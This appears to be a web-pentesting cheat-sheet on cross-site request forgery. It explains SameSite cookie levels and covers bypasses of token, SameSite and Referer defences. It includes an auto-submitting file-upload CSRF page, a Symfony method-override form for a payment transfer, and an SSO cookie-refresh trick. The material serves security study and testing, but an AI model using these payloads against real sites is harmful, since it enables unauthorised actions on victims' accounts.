# Cross-Site Request Forgery (CSRF)

CSRF Payload setting up a file into the form to be submitted:

```html
<html>

<head>
    <script>
        setTimeout(() => {

            const input = document.querySelector('input[type="file"]');

            const defaultFile = new File(
                ["<file content>"],
                "<filename>",
                { type: "<mime type>"}
            );

            const dt = new DataTransfer();
            dt.items.add(defaultFile);

            input.files = dt.files;

            const form = document.querySelector('form');
            form.submit()

        }, 500)


    </script>
</head>

<body>
    <form enctype="multipart/form-data" action="http://<target>" method="post"
        id="csrf">
        <button type="submit">CSRF</button>
        <input type="file" name="<fieldname>" />
    </form>
</body>

</html>
```
### SameSite Cookies

Some applications do not validate that the token belongs to the same session as the user who is making the request.

In the context of the SameSite, when determining whether a request is same-site or not, the **site** is considered as the `scheme` plus the `TLD + 1`.

**Example**: for the URL https://app.example.com, the **site** is considered as `https://` and `example.com`.

Note: the concept of **site** for the **SameSite** cookies is different from the concept of **origin** for the **SameOrigin** policy.
Instead, two URLs are considered to have the same **origin** if they share the exact same scheme, domain name, and port.

**Example**: https://app.example.com:443 IS the origin

Difference between site and origin:

- A site encompasses multiple domain names, whereas an origin only includes one.

SameSite supports three restriction levels:

- **Strict**: browsers will not send it in any cross-site requests.
- **Lax**: browsers will send the cookie in cross-site requests only for `GET` requests generated from a top-level navigation by the uses (ex: the user clicked a link). The cookie are not included in `POST` and background requests (images, scripts, iframes).
- **None**:  browsers will send this cookie in all requests to the site that issued it, even those that were triggered by completely unrelated third-party sites. When `SameSite` is set to `None`, the `Secure` attribute is mandatory for the cookie.

These levels can be explicitly set in the cookie definition with the `SameSite` attribute:

```
Set-Cookie: session=0F8tgdOhi9ynR1M9wa3ODa; SameSite=Strict
```

Generally, `Lax` is the default. When `Lax` is set by default (**not when it's explicited!**), browsers wait 120 seconds for **top-level** `POST` requests before enforce the `Lax` restrictions. This is needed in order to not break SSO mechanisms which involve cross-site requests.

Note: Applications that accept only POST requests with `application/json` content type **ARE NOT** vulnerable to CSRF since `<form>` do not support this mime type in his `enctype` attribute (that determines the mime type to use when submitting data with the form).
### Bypasses

#### Generic Bypasses

- Some applications correctly validate the token when the request uses the **POST** method but skip the validation when the **GET** method is used; try switching the method to GET.
- Some applications correctly validate the token when it is present but skip the validation if the token is omitted.
- Some applications do not validate that the token belongs to the same session as the user who is making the request; an attacker could generate a valid CSRF token simply by using its legit account.

#### SameSite Cookie Bypasses

It's possible to bypass a `Lax` SameSite policy by forcing the request method to be `GET`; even if an ordinary GET request isn't allowed, some frameworks provide ways of overriding the method specified in the request line.

*Symfony* supports the `_method` parameter in forms, which takes precedence over the normal method for routing purposes:

```html
<form action="https://vulnerable-website.com/account/transfer-payment" method="POST">
    <input type="hidden" name="_method" value="GET">
    <input type="hidden" name="recipient" value="hacker">
    <input type="hidden" name="amount" value="1000000">
</form>
```

Note: Other frameworks support a variety of similar parameters.

It could be possible to bypass a `Strict` SameSite restriction by abusing some client-side vulnerabilities such as XSS or DOM-based open redirects; since client-sides redirects are not treated as server-side redirects by the browsers, **being the requests actually same-site**, the cookies and will be included.

When dealing with SSO, **if a client-side gadget that enables to refresh the SSO cookie is found**, could be possible to abuse the 120 seconds window wherein the browsers do not apply the `Lax` restrictions for top-level requests.

- Find a client-side gadget
- Use a top-level navigation to force the SSO cookie refresh; it must be a top-level navigation* so that the cookies are passed to the request to the SSO provider. Being already authenticated, the user shouldn't be asked to login again, a new cookie should just be issued.
- Perform the CSRF attack within the 120 seconds window.

**Note**: after the refresh the victim should be redirected to the attacker site in order to perform the CSRF attack; this isn't easy feasible. A better approach is to force the browser to open a new tab for the refresh:

```javascript
// use windows.onclick in order to prevent popup to be blocked by default by the browser
window.onclick = () => {
    window.open('https://vulnerable-website.com/login/sso');
}
```

#### Referer Bypasses

Some applications validate the `Referer` header when it is present in requests but skip the validation if the header is omitted. 

Force the browser to drop the `Referer` header by setting the following `<meta>` within the page hosting the CSRF attack:

```html
<meta name="referrer" content="no-referrer">
```

Modern browsers, in order to attempt to mitigate the risk of data leaking, generally strip query strings from the `Referer` value, which may contain sensitive data.
This behaviour can be overridden by setting the  header `Referrer-Policy` with the value `unsafe-url`, or by including the following `<meta>`, in the CSRF attack:

```html
<meta name="referrer" content="unsafe-url">
```